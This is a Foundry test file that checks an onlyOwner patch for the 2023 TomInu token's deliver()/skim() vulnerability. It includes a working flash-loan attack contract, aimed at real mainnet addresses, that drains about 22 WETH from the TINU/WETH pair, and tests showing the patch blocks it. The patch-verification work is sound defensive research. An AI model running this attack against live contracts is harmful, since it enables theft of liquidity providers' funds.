// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.17;

import "forge-std/Test.sol";

// Patch verification for the TomInu (TINU, Jan 2023) deliver() + skim() pair drain.
//
// The fix (patch/fix.diff): TomInu.deliver() gets the `onlyOwner()` modifier the token
// already uses for excludeAccount(), setExcludeFromFee() and every other setter. The
// patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/TomInu.sol) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-01-TINU_exp -vv

interface ITinu {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function deliver(uint256) external;
    function owner() external view returns (address);
    function isExcluded(address) external view returns (bool);
    function totalFees() external view returns (uint256);
}

interface IWeth {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IBalancerVault {
    function flashLoan(address, address[] memory, uint256[] memory, bytes memory) external;
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256,
        uint256,
        address[] calldata,
        address,
        uint256
    ) external;
    function swapExactETHForTokensSupportingFeeOnTransferTokens(uint256, address[] calldata, address, uint256)
        external
        payable;
}

interface IPair {
    function skim(address) external;
    function swap(uint256, uint256, address, bytes memory) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

IWeth constant WETH = IWeth(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
ITinu constant TINU = ITinu(0x2d0E64B6bF13660a4c0De42a0B88144a7C10991F);
IBalancerVault constant VAULT = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IRouter constant ROUTER = IRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
IPair constant TINU_WETH = IPair(0xb835752Feb00c278484c464b697e03b03C53E11B);

/// The DeFiHackLabs attack from test/TINU_exp.sol (testHack + receiveFlashLoan), moved
/// into its own contract so it can run against both versions. Profit stays here, as in
/// the PoC (which measures the WETH balance of the attacking contract).
contract TINUAttacker {
    function run() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 104.85 ether;
        VAULT.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory, bytes memory)
        external
    {
        WETH.approve(address(ROUTER), type(uint256).max);
        TINU.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(TINU);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            104.85 ether, 0, path, address(this), type(uint256).max
        );

        TINU.deliver(TINU.balanceOf(address(this)));
        TINU_WETH.skim(address(this));
        TINU.deliver(TINU.balanceOf(address(this)));
        TINU_WETH.swap(0, WETH.balanceOf(address(TINU_WETH)) - 0.01 ether, address(this), "");

        WETH.transfer(address(VAULT), amounts[0]);
    }
}

contract TINUPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x2d0e64b6bf13660a4c0de42a0b88144a7c10991f.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_489_408);
        vm.label(address(WETH), "WETH");
        vm.label(address(TINU), "TINU");
        vm.label(address(VAULT), "Balancer Vault");
        vm.label(address(ROUTER), "UniswapV2Router02");
        vm.label(address(TINU_WETH), "UniswapV2Pair: TINU-WETH");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(TINU), code);
    }

    /// Control: on the original token the attack drains the TINU/WETH pair's WETH.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWethBefore = WETH.balanceOf(address(TINU_WETH));
        TINUAttacker attacker = new TINUAttacker();
        attacker.run();

        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH after", WETH.balanceOf(address(TINU_WETH)), 18);
        assertEq(profit, 22_134_561_461_014_981_232, "attacker keeps ~22.13 WETH");
        assertEq(WETH.balanceOf(address(TINU_WETH)), 0.01 ether, "pair left with 0.01 WETH");
    }

    /// The patched token: the same attack reverts at deliver() and the pair keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH.balanceOf(address(TINU_WETH));
        uint256 pairTinuBefore = TINU.balanceOf(address(TINU_WETH));
        (uint112 r0Before, uint112 r1Before,) = TINU_WETH.getReserves();
        uint256 feesBefore = TINU.totalFees();

        TINUAttacker attacker = new TINUAttacker();
        vm.expectRevert("Ownable: caller is not the owner");
        attacker.run();

        (uint112 r0After, uint112 r1After,) = TINU_WETH.getReserves();
        emit log_named_decimal_uint("patched: pair WETH after", WETH.balanceOf(address(TINU_WETH)), 18);
        emit log_named_decimal_uint("patched: pair TINU after", TINU.balanceOf(address(TINU_WETH)), 9);
        assertEq(WETH.balanceOf(address(TINU_WETH)), pairWethBefore, "pair keeps its WETH");
        assertEq(TINU.balanceOf(address(TINU_WETH)), pairTinuBefore, "pair TINU balance not inflated");
        assertEq(r0After, r0Before, "reserve0 unchanged");
        assertEq(r1After, r1Before, "reserve1 unchanged");
        assertEq(TINU.totalFees(), feesBefore, "no reflections delivered");
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// deliver() is closed to everyone but the owner: a holder is rejected, the owner
    /// (slot 0 = Ownable._owner) can still deliver and the other holders receive it.
    function test_patched_deliverOnlyForOwner() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address admin = makeAddr("admin");
        emit log_named_address("owner at the fork block", TINU.owner());

        uint256 aliceBal = _buy(alice, 1 ether);
        vm.expectRevert("Ownable: caller is not the owner");
        vm.prank(alice);
        TINU.deliver(aliceBal / 2);

        // Give the token an owner we control (if it has one, it is just replaced).
        vm.store(address(TINU), bytes32(uint256(0)), bytes32(uint256(uint160(admin))));
        assertEq(TINU.owner(), admin, "slot 0 is _owner");
        uint256 adminBal = _buy(admin, 1 ether);
        assertFalse(TINU.isExcluded(admin), "admin is a reflection holder");
        uint256 feesBefore = TINU.totalFees();
        uint256 aliceBefore = TINU.balanceOf(alice);
        vm.prank(admin);
        TINU.deliver(adminBal / 2);
        assertEq(TINU.totalFees(), feesBefore + adminBal / 2, "owner's delivery recorded");
        assertGt(TINU.balanceOf(alice), aliceBefore, "holders receive the reflection");
    }

    /// Ordinary buys and transfers are unaffected by the patch.
    function test_patched_buyAndTransferStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 aliceBal = _buy(alice, 1 ether);
        vm.warp(block.timestamp + 1 days); // past the buy cooldown, if enabled

        vm.prank(alice);
        TINU.transfer(bob, aliceBal / 2);
        assertGt(TINU.balanceOf(bob), 0, "bob received TINU");
        assertLe(TINU.balanceOf(bob), aliceBal / 2, "bob gets at most the amount sent (after fees)");
    }

    function _buy(address who, uint256 eth) internal returns (uint256 bal) {
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(TINU);
        vm.deal(who, eth);
        vm.prank(who);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: eth}(0, path, who, block.timestamp);
        bal = TINU.balanceOf(who);
        assertGt(bal, 0, "bought TINU");
    }
}
